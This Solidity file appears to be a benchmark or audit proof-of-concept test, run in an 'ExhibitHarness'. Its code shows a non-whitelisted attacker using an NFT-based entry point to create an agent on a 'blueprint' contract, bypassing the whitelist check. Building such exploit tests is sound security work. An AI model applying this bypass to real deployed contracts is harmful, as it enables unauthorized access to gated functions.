// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract SimpleNFT_201_L08_r1 {
    mapping(uint256 => address) public ownerOf;

    function mint(address to, uint256 tokenId) external {
        ownerOf[tokenId] = to;
    }
}

contract Exploit_201_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        SimpleNFT_201_L08_r1 nft = new SimpleNFT_201_L08_r1();
        blueprint.setNFTContractAddress(address(nft));

        address whitelistedUser = address(0xB0B);
        address attacker = address(0xA77AC);
        _attacker(attacker);

        blueprint.addWhitelistAddress(whitelistedUser);
        nft.mint(whitelistedUser, 1);
        nft.mint(attacker, 2);

        bytes32 whitelistedProject = keccak256(abi.encodePacked("project-whitelisted"));
        bytes32 attackerProject = keccak256(abi.encodePacked("project-attacker"));

        vm.prank(whitelistedUser);
        blueprint.createAgentWithWhitelistUsers(
            whitelistedProject, "proposal-wl", address(0), "server", 1
        );

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            attackerProject,
            "proposal-attacker",
            address(0),
            "server",
            2
        );

        vm.startPrank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        vm.stopPrank();

        assertTrue(ok, "bypass failed");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "agent not created"
        );
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should remain non-whitelisted");
    }
}
